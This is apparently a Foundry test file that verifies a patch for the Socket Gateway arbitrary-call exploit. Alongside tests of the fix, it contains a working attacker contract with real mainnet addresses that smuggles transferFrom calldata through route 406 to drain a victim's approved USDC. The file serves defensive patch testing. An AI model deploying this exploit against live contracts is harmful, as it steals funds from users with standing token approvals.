// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Socket Gateway (Jan 2024) arbitrary-call exploit.
//
// The fix (patch/fix.diff): WrappedTokenSwapperImpl (route 406) no longer forwards the
// caller's `swapExtraData` as calldata. Its four wrap/unwrap calls are built by the route
// itself: `withdraw(amount)` on fromToken (wrapped -> native) and `deposit()` with
// `amount` ETH on toToken (native -> wrapped). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-01-SocketGateway_exp --match-path test/SocketGateway_patch.sol -vv

interface ISocketGateway {
    function executeRoute(uint32 routeId, bytes calldata routeData) external payable returns (bytes memory);
}

interface ISocketRoute {
    function performAction(
        address fromToken,
        address toToken,
        uint256 amount,
        address receiverAddress,
        bytes32 metadata,
        bytes calldata swapExtraData
    ) external payable returns (uint256);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

address constant GATEWAY = 0x3a23F943181408EAC424116Af7b7790c94Cb97a5;
address constant ROUTE_IMPL = 0xCC5fDA5e3cA925bd0bb428C8b2669496eE43067e; // route 406
address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant VICTIM = 0x7d03149A2843E4200f07e858d6c0216806Ca4242;
address constant NATIVE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
uint32 constant ROUTE_ID = 406;

/// The DeFiHackLabs attack from test/SocketGateway_exp.sol (same calls, same values),
/// moved into its own contract so it can run against both versions.
contract SocketGatewayAttacker {
    receive() external payable {}

    function run() external {
        ISocketGateway(GATEWAY).executeRoute(ROUTE_ID, getRouteData(USDC, VICTIM));
        require(IERC20Min(USDC).balanceOf(address(this)) > 0, "no usdc gotten");
    }

    function getCallData(address token, address user) internal view returns (bytes memory) {
        require(IERC20Min(token).balanceOf(user) > 0, "no amount of usdc for user");
        return abi.encodeWithSelector(
            IERC20Min.transferFrom.selector, user, address(this), IERC20Min(token).balanceOf(user)
        );
    }

    function getRouteData(address token, address user) internal view returns (bytes memory) {
        return abi.encodeWithSelector(
            ISocketRoute.performAction.selector, token, token, 0, address(this), bytes32(""), getCallData(USDC, user)
        );
    }
}

/// A WETH9-style wrapped native token for the functionality tests. The fork state of this
/// PoC (anvil_state.json) only holds the accounts the attack touches, so mainnet WETH is
/// not available; the route takes the wrapped token as a parameter, so any WETH9-shaped
/// token exercises the same code path.
contract TestWETH {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
    }

    function withdraw(uint256 wad) external {
        require(balanceOf[msg.sender] >= wad, "balance");
        balanceOf[msg.sender] -= wad;
        payable(msg.sender).transfer(wad);
    }

    function approve(address spender, uint256 wad) external returns (bool) {
        allowance[msg.sender][spender] = wad;
        return true;
    }

    function transfer(address to, uint256 wad) external returns (bool) {
        return transferFrom(msg.sender, to, wad);
    }

    function transferFrom(address from, address to, uint256 wad) public returns (bool) {
        require(balanceOf[from] >= wad, "balance");
        if (from != msg.sender && allowance[from][msg.sender] != type(uint256).max) {
            require(allowance[from][msg.sender] >= wad, "allowance");
            allowance[from][msg.sender] -= wad;
        }
        balanceOf[from] -= wad;
        balanceOf[to] += wad;
        return true;
    }
}

contract SocketGatewayPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xcc5fda5e3ca925bd0bb428c8b2669496ee43067e.hex";
    bytes4 constant SWAP_FAILED = bytes4(keccak256("SwapFailed()"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_021_453);
        vm.label(GATEWAY, "SocketGateway");
        vm.label(ROUTE_IMPL, "WrappedTokenSwapperImpl");
        vm.label(USDC, "USDC");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(ROUTE_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original route the victim's USDC is pulled through its approval to the gateway.
    function test_vulnerable_drainsApprovedUser() public {
        uint256 victimBefore = IERC20Min(USDC).balanceOf(VICTIM);
        SocketGatewayAttacker attacker = new SocketGatewayAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker USDC", IERC20Min(USDC).balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: victim USDC after", IERC20Min(USDC).balanceOf(VICTIM), 6);
        assertEq(victimBefore, 656_424_984_436, "victim's PoC balance");
        assertEq(IERC20Min(USDC).balanceOf(address(attacker)), victimBefore, "attacker took the victim's whole balance");
        assertEq(IERC20Min(USDC).balanceOf(VICTIM), 0, "victim drained");
    }

    /// The patched route: the same attack reverts with SwapFailed() and the victim keeps its USDC.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = IERC20Min(USDC).balanceOf(VICTIM);
        uint256 allowanceBefore = IERC20Min(USDC).allowance(VICTIM, GATEWAY);
        SocketGatewayAttacker attacker = new SocketGatewayAttacker();

        vm.expectRevert(SWAP_FAILED);
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDC", IERC20Min(USDC).balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: victim USDC after", IERC20Min(USDC).balanceOf(VICTIM), 6);
        assertEq(IERC20Min(USDC).balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(IERC20Min(USDC).balanceOf(VICTIM), victimBefore, "victim keeps its USDC");
        assertEq(IERC20Min(USDC).allowance(VICTIM, GATEWAY), allowanceBefore, "approval untouched");
    }

    /// Even with a real wrapped token as fromToken, a smuggled transferFrom payload is ignored:
    /// the route only ever sends withdraw(amount), so another user's approval is never spent.
    function test_patched_swapExtraDataIgnoredForWrappedToken() public {
        _applyPatch();
        TestWETH weth = new TestWETH();
        address alice = makeAddr("alice");
        address attacker = makeAddr("attacker");
        vm.deal(alice, 5 ether);
        vm.startPrank(alice);
        weth.deposit{value: 5 ether}();
        weth.approve(GATEWAY, type(uint256).max); // standing approval, as Socket users had
        vm.stopPrank();

        bytes memory steal = abi.encodeWithSelector(IERC20Min.transferFrom.selector, alice, attacker, 5 ether);
        bytes memory routeData = abi.encodeWithSelector(
            ISocketRoute.performAction.selector, address(weth), NATIVE, 0, attacker, bytes32(0), steal
        );
        vm.prank(attacker);
        ISocketGateway(GATEWAY).executeRoute(ROUTE_ID, routeData); // a 0-amount unwrap: succeeds, moves nothing

        assertEq(weth.balanceOf(alice), 5 ether, "alice keeps her WETH");
        assertEq(weth.balanceOf(attacker), 0, "attacker gets no WETH");
        assertEq(attacker.balance, 0, "attacker gets no ETH");
    }

    /// The route still does its job: unwrap WETH -> ETH and wrap ETH -> WETH for an honest user.
    function test_patched_wrapAndUnwrapStillWork() public {
        _applyPatch();
        TestWETH weth = new TestWETH();
        address bob = makeAddr("bob");
        vm.deal(bob, 3 ether);

        // native -> wrapped: 2 ETH in, 2 WETH out to bob
        vm.prank(bob);
        ISocketGateway(GATEWAY).executeRoute{value: 2 ether}(
            ROUTE_ID,
            abi.encodeWithSelector(
                ISocketRoute.performAction.selector, NATIVE, address(weth), 2 ether, bob, bytes32(0), bytes("")
            )
        );
        assertEq(weth.balanceOf(bob), 2 ether, "wrapped");
        assertEq(bob.balance, 1 ether, "paid 2 ETH");

        // wrapped -> native: 1.5 WETH in, 1.5 ETH out to bob
        vm.startPrank(bob);
        weth.approve(GATEWAY, 1.5 ether);
        ISocketGateway(GATEWAY).executeRoute(
            ROUTE_ID,
            abi.encodeWithSelector(
                ISocketRoute.performAction.selector, address(weth), NATIVE, 1.5 ether, bob, bytes32(0), bytes("")
            )
        );
        vm.stopPrank();
        assertEq(weth.balanceOf(bob), 0.5 ether, "unwrapped WETH");
        assertEq(bob.balance, 2.5 ether, "received 1.5 ETH");
        assertEq(weth.balanceOf(GATEWAY), 0, "gateway keeps no WETH");
    }
}
